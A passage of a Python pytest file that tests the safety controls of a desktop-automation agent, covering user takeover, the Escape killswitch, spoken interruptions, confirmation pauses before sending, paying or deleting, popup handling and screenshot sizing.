        [(x, y)] = desk.backend.clicks
        assert abs(x - 1780) <= 1 and abs(y - 250) <= 1  # the middle of the second monitor

    asyncio.run(go())


def test_what_is_on_the_screen_can_be_taken_away_again(make):
    drawn = []
    make(draw=lambda *what: drawn.append(what)).draw(Clear())
    assert drawn == [("clear", (), "")]


def test_an_app_that_is_in_front_already_is_not_waited_for(make, clock, monkeypatch):
    async def opened(name):
        return Opened("app", name, "focused", {"address": "0xa"})

    monkeypatch.setattr(d, "open_target", opened)
    desk = make()

    async def go():
        await desk.run(Step('open "Files"', "Files"))
        t0 = clock.now
        await desk.look()
        return clock.now - t0

    assert asyncio.run(go()) < 1


@pytest.mark.parametrize("fixed, found", [(0, SECOND if sys.platform.startswith("linux") else None), (1, None)])
def test_the_monitor_of_a_window(monkeypatch, fixed, found):
    from freefall.capture import displays

    monkeypatch.setattr(displays, "list_displays", lambda: [DISPLAY, SECOND])
    got = d.where({"at": [1300, 10], "size": [400, 300]}, Config(display=fixed))
    assert got == ((found, 1280) if found else None)
    assert d.where({}, Config()) is None


# --- the user and their hands


@pytest.fixture
def watched(make):
    def build(*args, **more):
        desk = make(*args, **more)
        monitor = UserInputMonitor(desk.killswitch)
        desk.watch(monitor)
        return desk, monitor

    return build


def test_their_hand_on_the_mouse_only_makes_it_wait(watched, clock):
    desk, monitor = watched()

    async def go():
        for _ in range(3):
            monitor.handle("mouse_move", None, False)
        t0 = clock.now
        out = await steps(desk, ("click 640 400", "Next"), ('type "a"', "field"))
        return out, clock.now - t0

    out, took = asyncio.run(go())
    assert out == [None, None] and 0.3 < took < 1 and desk.backend.clicks == [(640, 400)]


def test_after_a_click_of_theirs_hyprfall_looks_again_before_it_goes_on(watched):
    desk, monitor = watched()

    async def go():
        assert await desk.run(Step("click 640 400", "Next")) is None
        monitor.handle("mouse_down", None, False)
        why = await desk.run(Step("click 100 100", "Weiter"))
        assert "used the mouse or the keyboard" in why and desk.backend.clicks == [(640, 400)]
        await desk.look()
        assert await desk.run(Step("click 100 100", "Weiter")) is None

    asyncio.run(go())
    assert not desk.killswitch.stopped


def test_escape_ends_it_for_good(watched):
    desk, monitor = watched()
    desk.backend.on_event = lambda e: monitor.handle("key_down", 53, False) if desk.backend.typed == "a" else None
    out = act(desk, ('type "a"', "field"), ("click 640 400", "Weiter"))
    assert out == ["stopped"] and desk.killswitch.reason == d.ESCAPE
    assert act(desk, ("click 640 400", "Weiter")) == ["stopped"] and not desk.backend.clicks


def test_any_touch_stops_it_if_they_want_that(watched):
    desk, monitor = watched(stops_on_touch=True)
    desk.backend.on_event = lambda e: monitor.handle("mouse_move", None, False) if desk.backend.typed == "a" else None
    assert act(desk, ('type "a"', "field"), ("click 640 400", "Weiter"))[-1] == "stopped"
    assert desk.killswitch.reason == d.TOOK_OVER and not desk.backend.clicks


def test_who_keeps_working_has_taken_over(watched, monkeypatch):
    desk, _ = watched()
    monkeypatch.setattr(d, "modifiers_down", lambda monitor: True)
    assert act(desk, ('type "q"', "field")) == ["stopped"] and not desk.backend.events
    assert desk.killswitch.reason == d.TOOK_OVER


def test_input_before_the_first_step_and_in_a_question_is_no_takeover(watched):
    def answer():
        monitor.handle("mouse_down", None, False)
        return True

    desk, monitor = watched(answer=answer)
    monitor.handle("key_down", None, False)
    assert act(desk, ("click 640 400", "Senden")) == [None] and desk.backend.clicks


def test_escape_twice_in_a_question_stops(watched):
    def answer():
        monitor.handle("key_down", 53, False, now=1.0)
        monitor.handle("key_down", 53, False, now=1.2)
        return True

    desk, monitor = watched(answer=answer)
    assert act(desk, ("click 640 400", "Senden")) == ["stopped"]
    assert desk.killswitch.reason == "Esc pressed twice" and not desk.backend.clicks


@pytest.mark.parametrize("holds", [[True], [True, True], [False], [True, False], [False, True]])
def test_escape_ends_it_while_only_their_voice_holds_it(watched, holds):
    """With a hand at the key or in the box it means something else there."""
    desk, monitor = watched()
    for voice in holds:
        desk.hold(voice)
    monitor.handle("key_down", 53, False, now=1.0)
    assert desk.killswitch.stopped == all(holds)
    desk.go_on()
    desk.hold(voice=True)
    monitor.handle("key_down", 53, False, now=9.0)
    assert desk.killswitch.reason == d.ESCAPE, "it starts anew every time"


@pytest.mark.parametrize("voice", [True, False])
def test_what_they_touch_while_they_speak_counts_unless_they_are_at_the_key(watched, voice):
    desk, monitor = watched()

    async def go():
        await desk.run(Step("click 640 400", "Next"))
        desk.hold(voice)
        monitor.handle("mouse_down", None, False)
        desk.go_on()
        return await desk.run(Step("click 100 100", "Weiter"))

    assert ("used the mouse" in (asyncio.run(go()) or "")) == voice
    desk, monitor = watched(stops_on_touch=True)
    act(desk, ("click 640 400", "Next"))
    desk.hold(voice)
    monitor.handle("mouse_move", None, False)
    assert desk.killswitch.stopped == voice


@pytest.mark.parametrize(
    "said, then, why",
    [
        ("Schreib Anna, dass ich komme", lambda desk: setattr(desk, "void", True), "the person has said something new"),
        ("Schreib Anna, dass ich komme", lambda desk: desk.stop("Esc"), "stopped"),
        ("Schau dir das an", lambda desk: None, "refused: "),  # they are asked, and say no
        ("Schreib Anna, dass ich komme", lambda desk: None, None),
    ],
)
def test_a_message_is_not_sent_when_they_say_no_while_it_is_typed(make, said, then, why):
    desk = make(said, answer=False)
    desk.backend.on_event = lambda e: then(desk) if desk.backend.typed == "Ich komme" else None
    [got] = act(desk, ('type "Ich komme\\n"', "Nachricht an Anna"))
    assert desk.backend.typed == "Ich komme" and desk.backend.presses == ([] if why else ["return"])
    if why in (None, "stopped"):
        assert got == why
    else:
        assert got.startswith(f"the text is in the field, but Return was not pressed: {why}")
        assert desk.done == ["type on Nachricht an Anna, not to its end"]


def test_a_text_that_was_not_typed_to_its_end_says_how_far_it_came(make):
    desk = make()
    desk.backend.on_event = lambda e: setattr(desk, "void", desk.backend.typed == "ab")
    [why] = act(desk, ('type "a\\nb\\nc\\n"', "Nachricht an Anna"))
    assert why == "typed only as far as 'a b': the person has said something new" and desk.backend.typed == "ab"


FINAL = [
    ("Schick das an Anna", "click 640 400", "Senden"),
    ("lösch die Datei im Terminal", 'type "rm a.txt\\n"', "Terminal"),
    ("kauf das", "click 640 400", "Jetzt bezahlen"),
]


@pytest.mark.parametrize(
    "said, line, on, waits",
    [
        *((*each, True) for each in FINAL),
        ("schau dir das an", "click 640 400", "Senden", True),  # they are asked, and say yes
        ("melde dich an", "click 640 400", "Anmelden", False),
        ("Schick das an Anna", 'type "Hallo"', "Nachricht an Anna", False),
        ("mach das", "click 640 400", "Weiter", False),
    ],
)
def test_only_what_cannot_be_taken_back_waits_for_whoever_is_speaking(make, clock, said, line, on, waits):
    took = {}
    for speaking in (True, False):
        desk, t0 = make(said), clock.now
        desk.speaking = speaking
        assert act(desk, (line, on)) == [None] and desk.backend.events
        took[speaking] = clock.now - t0
    assert 0 <= took[True] - took[False] - (2 if waits else 0) < 0.1, "a film does not stop it for longer"
    assert took[False] < 0.2


@pytest.mark.parametrize("said, line, on", FINAL)
@pytest.mark.parametrize("no", [True, False])
def test_a_no_that_is_being_said_comes_before_what_cannot_be_taken_back(make, clock, said, line, on, no):
    desk = make(said)

    async def go():
        desk.speaking = True
        running = asyncio.create_task(desk.run(Step(line, on)))
        while clock.now < 1000.5:
            await asyncio.sleep(0)
        assert not running.done() and not desk.backend.events
        desk.speaking = desk.void = no  # it is known before they are silent
        return await running

    assert asyncio.run(go()) == (d.NOT_NOW if no else None) and bool(desk.backend.events) != no and clock.now < 1000.8


def test_nothing_runs_while_somebody_speaks(make, clock):
    desk = make()

    async def until(then):
        while clock.now < then:
            await asyncio.sleep(0)

    async def go():
        desk.hold()
        running = asyncio.create_task(desk.run(Step("click 640 400", "Next")))
        await until(1060)
        assert not running.done() and not desk.backend.events and desk.waits_for_user
        desk.go_on()
        assert await running is None and desk.backend.clicks
        desk.hold()
        running = asyncio.create_task(desk.run(Step("click 1 1", "Next")))
        await until(1070)
        desk.void = True  # they meant something else: that is known before they are silent
        assert "something new" in await running and len(desk.backend.clicks) == 1 and clock.now < 1070.2

    asyncio.run(go())


def test_a_stop_from_outside_reaches_a_running_wait(make):
    desk = make(killswitch=KillSwitch())

    async def go():
        running = asyncio.create_task(steps(desk, ("wait 5000", ""), ("click 640 400", "x")))
        await asyncio.sleep(0.1)
        desk.stop("test")
        return await asyncio.wait_for(running, 1)

    assert asyncio.run(go()) == ["stopped"] and not desk.backend.clicks


def test_what_they_say_ends_a_step_that_only_waits(make, clock):
    desk = make()

    async def go():
        running = asyncio.create_task(desk.run(Step("wait 5000", "")))
        while clock.now < 1001:
            await asyncio.sleep(0)
        desk.void = True
        return await running, await desk.run(Step("click 640 400", "x"))

    waited, clicked = asyncio.run(go())
    assert waited is None and "something new" in clicked and clock.now < 1002


def test_a_terminal_shows_what_ran_and_never_which_key(watched):
    lines = []
    desk, monitor = watched(trace=lines.append)
    act(desk, ("click 640 400", "Delete message"))
    monitor.on_user_input("key_down", 0, 0.0)
    assert "yes" in lines[0] and lines[1:] == ["click 640 400 [Delete message]: done", "the user's own key_down"]


# --- a yes


def test_a_yes_counts_only_for_what_was_on_the_screen(make):
    desk = make()

    async def confirm(cmd, verdict, on):
        desk.screen.label = "Delete all"
        return True

    desk._confirm = confirm
    out = act(desk, ("click 650 400", "Senden"))
    assert "the screen changed while the question was open" in out[0] and not desk.backend.clicks


def test_the_pointer_and_the_window_are_back_before_the_agreed_click(make):
    desk = make()

    async def confirm(cmd, verdict, on):
        desk.front["address"] = "0xdialog"
        return True

    desk._confirm = confirm
    act(desk, ("click 650 400", "Senden"))
    assert desk.front["address"] == "0xa" and desk.backend.clicks == [(650, 400)]
    first = desk.backend.events[0]
    assert (first.kind, first.x, first.y) == ("mouse_move", 5.0, 5.0)


def test_a_yes_is_worth_nothing_when_the_window_is_gone(make, monkeypatch):
    desk = make()

    def gone(address):
        raise hypr.HyprlandError("no such window")

    monkeypatch.setattr(hypr, "focus_window", gone)
    out = act(desk, ("click 650 400", "Senden"))
    assert "the screen changed while the question was open" in out[0] and not desk.backend.clicks


def test_a_yes_counts_although_somebody_said_something_while_it_was_open(make):
    def answer():
        desk.void = True  # "hast du Hunger"
        return said

    ran = []

    async def tell(what):
        ran.append(what)
        return SimpleNamespace(problem=None, what="")

    for said in (True, False):
        desk = make(answer=answer, desk=tell)
        assert (act(desk, ("desk close", "")) == [None]) == said and len(ran) == 1
        desk.void = False
        desk.backend.way = lambda x, y: iter([0.0, 0.0])  # the pointer glides there, and halts for whatever they say
        out = act(desk, ("click 650 400", "Senden"))
        assert desk.asked and (out == [None]) == said and bool(desk.backend.clicks) == said


@pytest.mark.parametrize(
    "line, on, still_speaking",
    [
        ("click 650 400", "Senden", True),
        ("click 650 400", "Senden", False),
        ("click 650 400", "Verwerfen", False),
        ("desk close", "", True),
    ],
)
def test_a_yes_and_at_once_a_no_is_a_no(make, line, on, still_speaking):
    ran = []

    async def tell(what):
        ran.append(what)
        return SimpleNamespace(problem=None, what="")

    async def confirm(cmd, verdict, on):
        loop = asyncio.get_running_loop()
        if still_speaking:
            desk.hold(voice=True)
            loop.call_later(0.05, desk.go_on)
        loop.call_later(0.04 if still_speaking else 0, setattr, desk, "void", True)
        return True

    desk = make(desk=tell)
    desk._confirm = confirm
    grab = desk.screen.grab
    desk.screen.grab = lambda *args: time.sleep(0.02) or grab(*args)  # as long as a real one
    assert act(desk, (line, on)) == [d.NOT_NOW] and not desk.backend.clicks and not ran


@pytest.mark.parametrize(
    "asked_for, aside, line, on, asks",
    [
        ("lösch die Mails", "", "press del", "report.pdf in Files", False),
        ("lösch die Mails", "nein, nicht löschen", "press del", "report.pdf in Files", True),
        ("schliess das Fenster", "", "click 640 400", "Verwerfen", True),
        # Taken for a wish, each of these would be a yes.
        ("schliess das Fenster", "nein, nicht speichern", "click 640 400", "Verwerfen", True),
        ("schau dir das an", "nicht an Anna schicken", "press return", "Nachricht an Anna", True),
        ("kauf das", "nicht bezahlen", "press return", "", True),
    ],
)
def test_what_may_have_been_for_somebody_else_takes_a_yes_back_but_gives_none(make, asked_for, aside, line, on, asks):
    desk = make(asked_for, answer=False, asks={"other": "never"})
    desk.words, desk.asides = [asked_for, *([aside] if aside else [])], [aside] if aside else []
    act(desk, (line, on))
    assert bool(desk.asked) == asks


def test_a_blinking_cursor_next_to_the_target_is_the_same_place():
    before = Image.new("RGB", (400, 200), "white")
    now = before.copy()
    ImageDraw.Draw(now).rectangle((180, 90, 181, 110), fill="black")
    cmd = parse_line("click 200 100", width=400, height=200)
    assert d.same_place(before, now, cmd)
    ImageDraw.Draw(now).rectangle((180, 90, 220, 110), fill="black")
    assert not d.same_place(before, now, cmd)


# --- the pause before what sends or deletes


@pytest.fixture
def pausing(watched):
    """`meanwhile(desk, monitor)` runs while the pause is shown; what it gives
    back is the answer."""

    def build(request="Schick das an Anna", meanwhile=lambda desk, monitor: None, **more):
        shown = []

        async def review(text, seconds):
            shown.append((text, seconds))
            if (answer := meanwhile(desk, monitor)) is None:
                await asyncio.sleep(0.05)
            return answer is not False

        settings = {"answer": False, "review_s": 3, "review": review, "announce": Words("de").review}
        desk, monitor = watched(request, **{**settings, **more})
        desk.shown = shown
        return desk

    return build


@pytest.mark.parametrize(
    "said, line, on, text",
    [
        ("Schick das an Anna", "click 640 400", "Senden", "Klickt gleich auf „Senden“"),
        ("Schick das an Anna", "press return", "Nachricht an Anna", "Drückt gleich die Eingabetaste in „Nachricht an"),
        ("Veröffentliche den Beitrag", "click 640 400", "Publish", "Klickt gleich auf „Publish“"),
        ("Schick die Mail ab", "press ctrl+return", "", "Drückt gleich Ctrl+Return"),
        ("lösch die Datei", "press del", "report.pdf in Files", "Löscht gleich „report.pdf in Files“"),
        ("lösch die Datei", "press shift+del", "report.pdf in Files", "Löscht gleich „report.pdf in Files“"),
        ("lösch die Datei", "drag 640 400 700 700", "Trash", "Zieht gleich „Trash“"),
        ("lösch die Datei im Terminal", 'type "rm a.txt\\n"', "Terminal", "Führt gleich „rm a.txt“ aus"),
    ],
)
def test_who_wants_a_pause_can_stop_what_sends_or_deletes(pausing, said, line, on, text):
    desk = pausing(said)
    assert act(desk, (line, on)) == [None] and desk.backend.events and not desk.asked
    assert len(desk.shown) == 1 and desk.shown[0][0].startswith(text) and desk.shown[0][1] == 3
    desk = pausing(said, lambda desk, monitor: False)
    assert "has stopped it" in act(desk, (line, on))[0] and not desk.backend.events


def test_nothing_else_has_a_pause(pausing):
    desk = pausing("schreib Anna, kauf das und schau im Terminal nach", answer=True, asks={"pay": "always"})
    steps_ = [
        ("click 640 400", "Weiter"),
        ('type "Bitte lösch die Datei"', "Nachricht an Anna"),
        ("press return", "Suchfeld"),
        ('type "ls\\n"', "Terminal"),
        ("scroll 640 400 0 100", "Papierkorb"),
    ]
    assert act(desk, *steps_) == [None] * len(steps_) and not desk.shown and not desk.asked
    assert act(desk, ("click 640 400", "Jetzt bezahlen")) == [None] and desk.asked and not desk.shown


def test_a_command_in_a_terminal_has_its_pause_when_return_runs_it(pausing):
    desk = pausing("lösch a.txt im Terminal")
    assert act(desk, ('type "rm a.txt"', "Terminal")) == [None] and not desk.shown
    assert act(desk, ("press return", "Terminal")) == [None] and len(desk.shown) == 1


def test_a_question_that_was_answered_has_no_pause_as_well(pausing):
    desk = pausing("schau dir das an", answer=True)
    assert act(desk, ("click 640 400", "Senden")) == [None] and desk.asked and not desk.shown


def test_without_a_pause_nothing_takes_longer(make):
    pictures = {}
    for seconds in (0, 0.05):
        desk = make("Schick das an Anna", review_s=seconds)
        before = desk.screen.grabs
        t0 = time.monotonic()
        assert act(desk, ("click 640 400", "Senden")) == [None] and desk.backend.clicks
        pictures[seconds] = desk.screen.grabs - before
        assert time.monotonic() - t0 >= seconds
    assert pictures[0] == 0 and pictures[0.05] > 0


@pytest.mark.parametrize("kind", ["mouse_move", "mouse_down", "key_down"])
def test_their_hand_in_the_pause_keeps_only_that_step_from_running(pausing, kind):
    desk = pausing(meanwhile=lambda desk, monitor: monitor.handle(kind, None, False))
    out = act(desk, ("click 640 400", "Senden"), ("click 1 1", "next"))
    assert len(out) == 1 and "has stopped it. Do not try another way" in out[0]
    assert not desk.backend.events and not desk.killswitch.stopped


@pytest.mark.parametrize(
    "meanwhile, why",
    [
        (lambda desk, monitor: monitor.handle("key_down", 53, False), "stopped"),
        (lambda desk, monitor: desk.stop("said"), "stopped"),
        (lambda desk, monitor: setattr(desk, "void", True), "said something new"),
        (lambda desk, monitor: setattr(desk.screen, "label", "Delete all"), "the screen changed"),
        (lambda desk, monitor: desk.front.update(address="0xb"), "the screen changed"),
    ],
)
def test_what_else_ends_the_pause_without_the_step(pausing, meanwhile, why):
    desk = pausing(meanwhile=meanwhile)
    out = act(desk, ("click 650 400", "Senden"))
    assert len(out) == 1 and why in out[0] and not desk.backend.events


def test_who_speaks_in_the_pause_is_heard_out(pausing):
    desk = pausing(meanwhile=lambda desk, monitor: desk.hold())

    async def go():
        running = asyncio.create_task(desk.run(Step("click 640 400", "Senden")))
        await asyncio.sleep(0.4)
        assert desk.shown and not running.done() and not desk.backend.events
        desk.go_on()  # it was nothing for hyprfall
        return await asyncio.wait_for(running, 1)

    assert asyncio.run(go()) is None and desk.backend.clicks


@pytest.mark.parametrize(
    "ends_it",
    [
        lambda desk, monitor: monitor.handle("key_down", 53, False),
        lambda desk, monitor: monitor.handle("mouse_move", None, False),
        lambda desk, monitor: setattr(desk, "void", True),  # they said something else
    ],
)
def test_the_pause_ends_at_once_and_what_shows_it_is_gone_before_anything_else(pausing, ends_it):
    log, ended = [], []

    async def review(text, seconds):
        try:
            await asyncio.sleep(0.2)
            ended.append(time.monotonic())
            ends_it(desk, desk.monitor)
            await asyncio.sleep(5)
        finally:
            log.append("gone")

    desk = pausing(review=review)
    desk._trace = lambda line: log.append(line.split(":")[-1].strip())
    out = act(desk, ("click 640 400", "Senden"))
    assert time.monotonic() - ended[0] < 0.5 and out[0] is not None and not desk.backend.events
    assert log.index("gone") < log.index("held back")


def test_the_pause_is_there_without_confirmations_too(pausing):
    gate = SafetyGate(None, platform="linux", confirmations=False)
    desk = pausing("mach das", lambda desk, monitor: False, gate=gate)
    out = act(desk, ("click 640 400", "Senden"))
    assert desk.shown and not desk.asked and "has stopped it" in out[0] and not desk.backend.events


# --- the way of the pointer


class Gliding(Backend):
    """Takes ten steps to get somewhere, from where it is."""

    def __init__(self):
        super().__init__()
        self.at, self.ways, self.on_step = 0.0, [], lambda n: None

    def way(self, x, y):
        self.ways.append((round(x), round(y)))
        for n in range(1, 11):
            self.at = n / 10
            self.on_step(n)
            yield 0.001


@pytest.fixture
def gliding(watched):
    def build(*args, **more):
        desk, monitor = watched(*args, **more)
        desk.backend = desk.executor.backend = Gliding()
        return desk, monitor

    return build


def test_the_pointer_goes_there_before_the_step(gliding):
    desk, _ = gliding()
    lines = [("click 640 400", "A"), ("drag 10 20 300 300", "B"), ("scroll 4 6 0 100", "C"), ("move 8 2", "D")]
    assert act(desk, *lines, ("press tab", "E"), ('type "a"', "E")) == [None] * 6
    assert desk.backend.ways == [(640, 400), (10, 20), (4, 6), (8, 2)] and desk.backend.clicks == [(640, 400), (10, 20)]


def test_on_another_monitor_it_goes_there(gliding):
    desk, _ = gliding()
    desk.display = SECOND
    desk.saw(d.View(SECOND, Image.new("RGB", (500, 250)), "0xa", frozenset({"bar"})))
    act(desk, ("click 100 100", "A"))
    assert desk.backend.ways == desk.backend.clicks == [(1481, 201)]  # the middle of that pixel


def test_their_hand_stops_the_pointer_on_its_way_and_then_it_sets_out_again(gliding):
    desk, monitor = gliding()
    seen = []

    def step(n):
        seen.append(n)
        if len(seen) == 4:
            monitor.handle("mouse_move", None, False)

    desk.backend.on_step = step
    assert act(desk, ("click 640 400", "A")) == [None]
    assert seen == [1, 2, 3, 4, *range(1, 11)] and desk.backend.clicks == [(640, 400)]


@pytest.mark.parametrize(
    "what, why",
    [
        (lambda desk, monitor: monitor.handle("key_down", 53, False), "stopped"),
        (lambda desk, monitor: desk.stop("said"), "stopped"),
        (lambda desk, monitor: monitor.handle("mouse_down", None, False), "used the mouse or the keyboard"),
        (lambda desk, monitor: setattr(desk, "void", True), "said something new"),
    ],
)
def test_it_stops_on_the_spot_and_clicks_nothing(gliding, what, why):
    desk, monitor = gliding()
    desk.backend.on_step = lambda n: what(desk, monitor) if n == 3 else None
    out = act(desk, ("click 640 400", "A"))
    assert why in out[0] and desk.backend.at == 0.3 and not desk.backend.events


def test_after_the_pause_their_hand_still_stops_it_until_it_is_clicked(pausing):
    desk = pausing()
    backend = desk.backend = desk.executor.backend = Gliding()

    def step(n):  # their hand is on the mouse on the first way of each request
        if n == 3 and len(backend.ways) in (1, 2):
            desk.monitor.handle("mouse_move", None, False)

    backend.on_step = step
    out = act(desk, ("click 640 400", "Senden"), ("click 640 400", "Weiter"))
    assert len(out) == 1 and "has stopped it. Do not try another way" in out[0]
    assert backend.at == 0.3 and len(backend.ways) == 1 and not backend.events
    # That goes for this one step. Before the next it only waits for them, as always.
    assert act(desk, ("click 640 400", "Weiter")) == [None] and len(backend.ways) == 3 and backend.clicks


def test_their_hand_at_the_very_end_of_the_pause_counts(pausing, monkeypatch):
    desk = pausing()
    grab, looks = desk._grab, []

    async def grabbed():
        looks.append(1)
        if desk.shown:  # it is over, and one more look goes before the click
            desk.monitor.handle("mouse_move", None, False)
        return await grab()

    monkeypatch.setattr(desk, "_grab", grabbed)
    out = act(desk, ("click 640 400", "Senden"))
    assert len(looks) == 2 and "has stopped it" in out[0] and not desk.backend.events


def test_it_waits_on_its_way_while_somebody_speaks(gliding):
    desk, _ = gliding()
    desk.backend.on_step = lambda n: desk.hold() if n == 3 and len(desk.backend.ways) == 1 else None

    async def go():
        running = asyncio.create_task(desk.run(Step("click 640 400", "A")))
        await asyncio.sleep(0.2)
        assert desk.backend.at == 0.3 and not running.done()
        desk.go_on()
        return await asyncio.wait_for(running, 1)

    assert asyncio.run(go()) is None and desk.backend.clicks == [(640, 400)]


def test_a_way_that_fails_is_no_reason_not_to_click(gliding):
    desk, _ = gliding()

    def broken(n):
        raise hypr.HyprlandError("timed out")

    desk.backend.on_step = broken
    assert act(desk, ("click 640 400", "A")) == [None] and desk.backend.clicks == [(640, 400)]


# --- popups


@pytest.fixture
def popup(make, monkeypatch):
    """A desk whose button is under a popup until `up` looks have passed."""
    desk = make()
    desk.up, desk.at_click = 0, []

    def layers():
        desk.up -= 1
        return {"bar", "popup"} if desk.up > 0 else {"bar"}

    class Covered(Screen):
        def grab(self, display, max_edge):
            image = super().grab(display, max_edge)
            if desk.up > 0:
                ImageDraw.Draw(image).rectangle((540, 360, 760, 440), fill="grey")
            return image

    monkeypatch.setattr(hypr, "layers", layers)
    desk.screen = Covered()
    desk.backend.on_event = lambda e: desk.at_click.append(desk.up > 0) if e.kind == "mouse_down" else None
    return desk


def test_a_popup_over_the_target_gets_no_click(popup):
    popup.up = 4
    act(popup, ("click 640 400", "Open"))
    assert popup.at_click == [False]


def test_a_popup_somewhere_else_is_no_reason_to_wait(popup):
    popup.up = 100
    act(popup, ("click 100 100", "Name field"), ('type "a"', "Name field"))
    assert popup.at_click == [True] and popup.up > 90


def test_a_popup_that_stays_is_waited_for_once(popup, monkeypatch):
    monkeypatch.setattr(d, "POPUP_MAX_S", 0.1)
    popup.up = 10**6
    act(popup, ("click 640 400", "Open"))
    looks = popup.up
    act(popup, ("click 640 400", "Open"))
    assert popup.at_click == [True, True] and looks - popup.up == 1


def _view(label="Send", layers=("bar",), color="white", display=None):
    screen = Screen()
    screen.label = label
    image = screen.grab(display or DISPLAY, 1280)
    if color != "white":
        image.paste(color, (0, 0, 640, 800))
    return d.View(display or DISPLAY, image, "0xa", frozenset(layers))


@pytest.mark.parametrize(
    "released, better",
    [
        (dict(label="Muted", layers=("bar", "popup")), "pressed"),  # only the popup is new
        (dict(label="Muted"), "released"),  # something changed, no popup
        (dict(layers=("bar", "popup"), color="navy"), "released"),  # another window as well
        (dict(label="Muted", layers=("bar", "popup"), display="second"), "released"),
    ],
)
def test_the_picture_is_the_one_without_the_microphone_popup(released, better):
    if released.get("display"):
        released = {**released, "display": replace(DISPLAY, display_id=1)}
    pressed, released = _view(), _view(**released)
    got = d.without_popup(pressed, released)
    assert got.image is {"pressed": pressed, "released": released}[better].image
    assert got.layers == {"bar"}, "the popup is not one of the usual surfaces"
    assert d.without_popup(None, released) is released and d.without_popup(pressed, None) is None


@pytest.mark.parametrize(
    "size, max_edge, model, edge",
    [
        ((1920, 1200), 1280, "claude-sonnet-5-6", 1280),
        ((1280, 720), 1280, "claude-sonnet-5-6", 1280),
        ((1080, 1920), 1280, "claude-sonnet-5-6", 1280),
        ((3840, 1200), 1280, "claude-sonnet-5-6", 2044),  # small print stays readable
        ((3840, 1200), 1280, "sonnet", 2044),
        ((3840, 1200), 1280, "claude-haiku-4-5", 1568),  # takes smaller pictures only
        ((3840, 1200), 1280, "claude-sonnet-4-20250514", 1568),
        ((1920, 1200), 1600, "claude-sonnet-5-6", 1600),  # as they set it
        ((3840, 2160), 4000, "claude-sonnet-5-6", 2576),  # as much as it takes
    ],
)
def test_the_picture_fits_the_monitor_and_the_model(size, max_edge, model, edge):
    display = replace(DISPLAY, width_pt=float(size[0]), height_pt=float(size[1]))
    assert d.picture_edge(display, max_edge, model) == edge
